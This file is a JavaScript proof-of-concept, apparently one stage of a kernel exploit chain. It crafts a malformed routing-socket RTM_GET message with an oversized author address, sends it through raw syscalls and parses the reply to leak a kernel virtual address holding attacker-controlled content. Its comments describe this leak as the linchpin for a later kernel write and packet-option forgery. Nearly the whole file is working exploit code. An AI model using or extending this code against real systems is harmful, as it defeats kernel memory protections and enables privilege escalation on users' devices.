// F12 +0x88 confirmation (agent B lead): is author+0x88 a DMAP ptr to route_output's malloc'd copy
// of our message, with author+0x90 = round_up(msglen,0x400) = buffer size? Falsifiable test: pad
// msglen PAST 0x400 so round_up jumps to 0x800. Expect: author+0x90 -> 0x800 (was 0x400 at msglen
// 0x2a8), and author+0x88 moves to a new VA (bigger malloc bucket). If so, +0x88 is the controlled-
// content kernel VA (buffer holds our echoed AUTHOR sockaddr + trailing padding). Markers go in the
// AUTHOR body / trailing padding (NOT DST/GENMASK -> reply builder rewrites slots 0/2).
// DMAP_base this boot = 0xffffd89d00000000. Read-only. Lint: ./lint.sh.

function poc_syscall(id, args = []) { return { rax: id, address: native_context.targets.syscall_wrapper, args: args }; }

const AF_ROUTE = 17, SOCK_RAW = 3, RTM_VERSION = 5, RTM_GET = 4;
const RTA_DST = 0x1, RTA_GENMASK = 0x8, RTA_AUTHOR = 0x40;
const RTM_HDR = 0x98, RTM_SEQ_MAGIC = 0x13371337, MSG_DONTWAIT = 0x80, SO_USELOOPBACK = 0x40;
const SYS_WRITE = 0x4, SYS_RECVFROM = 0x1d, SYS_SETSOCKOPT = 0x69, SYS_SOCKET = 0x61, SYS_NANOSLEEP = 0xf0;
const DMAP_BASE = 0xffffd89d00000000n;
// SOL_SOCKET (0xffff) is a core.js global.

let leak_state = null;

function poc_run() {
  const backing = native_context.stage.backing;

  const dst_off = RTM_HDR;               // 0x98
  const genmask_off = dst_off + 0x10;    // 0xa8
  const author_off = genmask_off + 0x100; // 0x1a8
  const author_len = 0xff;
  const trailing = 0x260;                // pad so msglen = 0x2a8 + 0x260 = 0x508 > 0x400
  const msglen = author_off + 0x100 + trailing; // 0x508 -> round_up(.,0x400)=0x800
  const msg = malloc(msglen);
  for (let i = 0; i < msglen; i += 8) write64(msg + i, 0n);

  write16(msg + 0x00, msglen);
  write8(msg + 0x02, RTM_VERSION);
  write8(msg + 0x03, RTM_GET);
  write32(msg + 0x0c, RTA_DST | RTA_GENMASK | RTA_AUTHOR);
  write32(msg + 0x14, RTM_SEQ_MAGIC);

  write8(msg + dst_off + 0x00, 0x10);
  write8(msg + dst_off + 0x01, AF_INET);
  write32(msg + dst_off + 0x04, 0x0100007f);

  write8(msg + genmask_off + 0x00, 0xff);

  write8(msg + author_off + 0x00, author_len);
  write8(msg + author_off + 0x01, AF_INET6);

  // Marker in trailing padding (survives the reply builder; proves content control at *(+0x88)).
  for (let i = 0; i < trailing; i += 8) write64(msg + author_off + 0x100 + i, 0x5353535353535353n);

  const reply_cap = 0x1000;
  const reply = malloc(reply_cap);
  const one = malloc(4); write32(one, 1);
  const ts = malloc(0x10); write64(ts + 0, 0n); write64(ts + 8, 10000000n);

  leak_state = { backing, reply_off: reply - backing, reply_cap, msglen };

  const sock = poc_syscall(SYS_SOCKET, [AF_ROUTE, SOCK_RAW, 0]); sock.socket = true;
  const opt = poc_syscall(SYS_SETSOCKOPT, [0, SOL_SOCKET, SO_USELOOPBACK, one, 4]); opt.fd = true;
  const wr = poc_syscall(SYS_WRITE, [0, msg, msglen]); wr.fd = true;
  const nap = poc_syscall(SYS_NANOSLEEP, [ts, 0]);
  const rd = poc_syscall(SYS_RECVFROM, [0, reply, reply_cap, MSG_DONTWAIT, 0, 0]); rd.fd = true;
  return [sock, opt, wr, nap, rd];
}

function poc_main() {
  if (!leak_state) { beacon('F12Z', 'state missing'); flush_beacons(); return; }
  const s = leak_state;
  const slot = (i) => stage_view.getInt32(RESULT_OFF + i * 8, true);
  const fd = slot(1), got = slot(5);
  const expect_size = (s.msglen + 0x3ff) & ~0x3ff;
  beacon('F12Z', `fd=${fd} write=${slot(3)} recv=${got} msglen=0x${s.msglen.toString(16)} expect round_up=0x${expect_size.toString(16)}`);
  flush_beacons();
  if (got <= 0) { beacon('F12Z', `VERDICT no reply (recv=${got}); retry.`); flush_beacons(); return; }

  const len = Math.min(got, s.reply_cap);
  const b = new Uint8Array(len);
  for (let i = 0; i < len; i++) b[i] = stage_view.getUint8(s.reply_off + i);

  let author = -1;
  for (let i = RTM_HDR; i + 1 < len; i++) { if (b[i] === 0xff && b[i + 1] === 0x1c) { author = i; break; } }
  if (author < 0) { beacon('F12Z', 'AUTHOR not found'); flush_beacons(); return; }

  const readq = (o) => { let v = 0n; for (let k = 7; k >= 0; k--) v = (v << 8n) | BigInt(b[o + k] | 0); return v; };
  const rbx = readq(author + 0x88);   // message-copy buffer ptr (B's claim)
  const r12 = readq(author + 0x90);   // buffer size = round_up(msglen,0x400)
  const guard = readq(author + 0xa8);
  beacon('F12Z', `author@0x${author.toString(16)} +0x88(rbx)=0x${rbx.toString(16)} +0x90(size)=0x${r12.toString(16)} +0xa8(&guard)=0x${guard.toString(16)}`);
  const rbxClass = rbx >= 0xffff800000000000n && rbx < 0xffffffff00000000n ? 'DMAP' : 'other';
  if (rbxClass === 'DMAP') beacon('F12Z', `+0x88 DMAP phys=0x${(rbx - DMAP_BASE).toString(16)}`);
  flush_beacons();

  let v;
  if (r12 === BigInt(expect_size) && rbxClass === 'DMAP') {
    v = `CONFIRMED: +0x90=round_up(msglen,0x400)=0x${r12.toString(16)} and +0x88 is a DMAP ptr => author+0x88 IS route_output's message-copy buffer. *(author+0x88)=0x${rbx.toString(16)} is a CONTROLLED-CONTENT kernel VA (holds our echoed AUTHOR + 0x53-marker trailing). LINCHPIN leaked directly. Next: aim F7 write / pktopts forge at this VA.`;
  } else if (r12 === 0x400n) {
    v = `+0x90 still 0x400 despite msglen=0x${s.msglen.toString(16)} — size is NOT round_up(msglen,0x400); B's +0x88 model is WRONG or the buffer is fixed-size. Re-examine.`;
  } else {
    v = `+0x90=0x${r12.toString(16)} (expected 0x${expect_size.toString(16)}), +0x88 class=${rbxClass}. Partial — inspect: size tracks msglen? ptr DMAP?`;
  }
  beacon('F12Z', `VERDICT ${v}`);
  flush_beacons();
}
